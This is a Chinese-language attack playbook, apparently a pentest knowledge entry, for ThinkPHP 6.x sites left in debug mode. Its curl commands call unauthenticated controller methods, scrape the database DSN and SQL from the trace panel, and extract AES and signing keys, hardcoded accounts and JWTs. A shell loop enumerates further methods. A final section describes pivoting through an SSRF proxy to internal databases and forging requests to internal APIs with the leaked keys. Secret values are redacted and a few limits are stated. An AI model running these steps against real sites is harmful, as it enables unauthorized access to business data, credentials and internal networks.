# ThinkPHP 6.x app_debug 全开 → 未鉴权业务方法直调 + trace 面板泄露 PDO DSN／SQL + 调试控制器泄露密钥

> 归类：info-leak（未授权信息暴露 / 配置缺陷）
> 适用：ThinkPHP 6.x（本例 6.1.4）自研站点，`app_debug=true`，线上残留 Data / Demo 类调试控制器

## 0. 一句话原理

ThinkPHP 的 URL → 控制器方法自动绑定 + `app_debug=true` 的 think_page_trace 面板，叠加成三件事：

1. **方法名即入口**：`GET /<Controller>/<method>` 直接调用该控制器里任意存在的 public 方法，若该方法本身没写鉴权（调试代码通常没有），就是**零凭证数据接口**。
2. **执行痕迹全打印**：trace 面板列出本次请求的所有 SQL、表名、查询次数，并在异常/var_dump 场景直接带出 **PDO DSN**（内网 DB host / dbname）。
3. **Xdebug var_export 明文回显**：`Demo` 这类调试控制器把内部 API 基址、AES 密钥、签名密钥、硬编码账号、现场签发的 JWT 全部打印到 HTML 里。

一条 GET 同时给到「数据面 + 数据库连接串 + 内部 API 基址 + 加密/签名密钥」。

## 1. 前置条件

- 目标对外可达（本例 nginx/openresty 反代到 PHP-FPM，80 端口直出）。
- 应用 `app_debug = true`（ThinkPHP 开发默认；本项目线上即如此）。
- 无需账号 / Cookie / Token / CSRF。
- 本机有系统代理时务必 `--noproxy '*'`，否则可能落到 CDN 首页看不到 trace。
- Xdebug 可选：有则 var_export 直接把拼接出的内网 URL 也打印出来，更省事；没有也能读到明文数组。

## 2. 复现步骤

### 2.1 先建阴性对照（这一步别省，否则无法证明不是统一伪造页）

```bash
T=http://<HOST>
curl -s -o - -w '\n[http %{http_code}]\n' "$T/Data/zzz"
```

期望：`404`，正文类似

```
<h1>方法不存在:app\controller\Data->zzz()</h1>
```

这就是 ThinkPHP 6 的「方法不存在」原生页 —— 记住它的样子，后面每个真实方法都要与它不同才算数。

### 2.2 无鉴权直调业务方法，拿真实数据

```bash
curl -s "$T/Data/test"
```

期望 200，正文为业务 JSON，形如：

```json
{"date":"<当天>","all_charge_amount":983,"yesterday_reg_charge":725,
 "3dayago_reg_charge":0,"7dayago_reg_charge":30,"morethan7_reg_charge":228}
```

> 数字是目标自身的营收统计，能对上日期即证明是真实查库结果，不是静态假页。

同一台机器上同类可直调的方法（本靶标实测存在）：

| 路径 | 效果 |
|---|---|
| `/Data/test` | 营收统计 JSON（当日/昨日/3 日/7 日/7 日以上充值额） |
| `/Demo/config` | 整站配置 + 内部 API 基址 + AES/签名密钥（var_export 明文） |
| `/Demo/user` | 硬编码账号 + 返回的 JWT + 含手机号的用户信息 |
| `/Demo/login`、`/Demo/list` | 回显内部接口路径（继续横向的指路牌） |

### 2.3 从 trace 面板抠数据库连接串（本条最值钱）

```bash
curl -s "$T/Data/test" > /tmp/r.html
grep -oE 'mysql:host=[^ <"&]+' /tmp/r.html
grep -iE 'think_page_trace|queries|\[ *[0-9]+ *\] *SELECT' /tmp/r.html | head -40
```

期望在页面尾部（`think_page_trace` 展开的 SQL 面板）看到：

- `mysql:host=<内网IP>;port=3306;dbname=<库名>;charset=utf8`
- 本次 6 条查询的完整 SQL（含真实表名，如 `<xxx>_log` 类账目表）

拿到 DSN 就等于知道内网数据库的 host/port/dbname，可直接接 SSRF 代理点（见同主机 `/demo/connect` 那条知识）或内网跳板去连库。

### 2.4 抠密钥 / 内部 API / 硬编码账号

```bash
curl -s "$T/Demo/config" | grep -iE 'aes|sign|secret|key|md5|http://[0-9]'
curl -s "$T/Demo/user"   | head -c 4000
```

本靶标这两个响应里出现过（**已脱敏**，复现时由目标现场返回）：

- AES 密钥：短串（4–8 位），字段名通常带 `aes`/`key`
- 签名密钥：20+ 位特殊字符混合，字段名带 `sign`
- 内部 API：`http://<内网IP>:<port>/api/...`
- 硬编码登录账号：`<REDACTED:ACCOUNT>` / `<REDACTED:PASSWORD>`
- 现场签发的 JWT 与带手机号的用户资料：`<REDACTED:JWT>`、`<REDACTED:PHONE>`

### 2.5 横向枚举更多方法（低成本）

```bash
for m in test index list info stat user config demo login charge report; do
  code=$(curl -s -o /tmp/m.out -w '%{http_code}' "$T/Data/$m")
  size=$(wc -c </tmp/m.out)
  grep -q '方法不存在' /tmp/m.out && echo "  - $m 404-notexist" || echo "!! /Data/$m $code ${size}B"
done
# Demo 控制器同理：for m in config user login list vip userinfo recharge
```

## 3. 判据（怎么算成立）

1. 目标方法 200 且返回**业务真实数据**；
2. 不存在的同名方法返回 404 + `方法不存在:app\controller\X->zzz()`（阴性对照不同）；
3. 响应尾部存在 `think_page_trace`，其中出现 `mysql:host=...;dbname=...` 形式的 DSN 与真实 SQL；
4. 密钥类响应里出现形如 `aes`/`sign` 字段的明文字符串，且用它可对内部 API 的签名/加密信封复算成功（复算成功才是硬证据）。

## 4. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 返回统一 200 但内容是站点首页/CDN 页 | 本机系统代理劫持 → 加 `--noproxy '*'` 直连 IP |
| 404 且正文是 TP 原生「控制器不存在」 | 控制器名大小写/前缀不对；试 `/data/test`、`/index.php/Data/test`、`?s=/Data/test` |
| 200 但无 trace 面板 | 目标 `app_debug=false`（则本条只剩「未鉴权业务方法」这一半，DSN 拿不到；改用报错注入/其它点） |
| trace 有面板但无 SQL 段 | 关闭了 `trace`/`show_error_msg`，或该方法未触库（换 `/Data/test` 这类统计方法） |
| `/Demo/config` 返回空白 | 内部 API 不可达时控制器可能 500；看 HTTP 码与 Xdebug 行判断是「路由在、下游挂」而非「路由没了」 |
| Xdebug 没打印拼接 URL | xdebug 关闭，正常现象；以「出现非空明文 Array/JSON」为准 |

## 5. 边界与已证否

- `/Data/zzz` **不是**同一个方法：404 + 方法不存在文案，说明不是「所有路径都回 200」的兜底路由，不要把它当证据。
- trace 面板只泄**本次请求**的 SQL/DSN，不提供任意 SQL 执行能力；别把这里当注入点，注入要另找参数。
- 硬编码账号是应用自身账号，**不要拿去撞库/字典**（本任务硬约束）；它的价值是登录后看后台，不是爆破。
- 密钥泄露只是「具备调用内部 API 的能力」，是否真能签出被接受的信封需按内部 API 的算法复算并验证一次。

## 6. 拿到之后往哪走（接力点）

1. **DSN → 内网数据库**：把 `mysql:host=<内网IP>;dbname=<库名>` 交给同主机 SSRF/代理点（`/demo/connect?url=...` 一类）做内网可达性验证，再谈读写；本靶标另有 `/demo/connect` 内网 API 代理条目可直接接。
2. **内部 API 基址 + 签名密钥 → 内部 SaaS 数据面**：用泄露的 sign/aes 复算信封，直接调 `http://<内网IP>:<port>/api/*`。
3. **JWT → 用户私有数据**：`/Demo/user` 现场签发的 token 立即用于带 token 的业务接口（有效期短）。
4. **方法枚举 → 更多无鉴权写接口**：同控制器里往往还有 `save`/`set`/`edit` 类方法，注意只做只读探测，避免生产写。

## 7. 脱敏说明

AES 密钥、签名密钥、硬编码账号口令、JWT、手机号在正文中都替换为 `<REDACTED:*>`；复现时由目标自身响应给出，不要把真实值写进任何文档或工单。
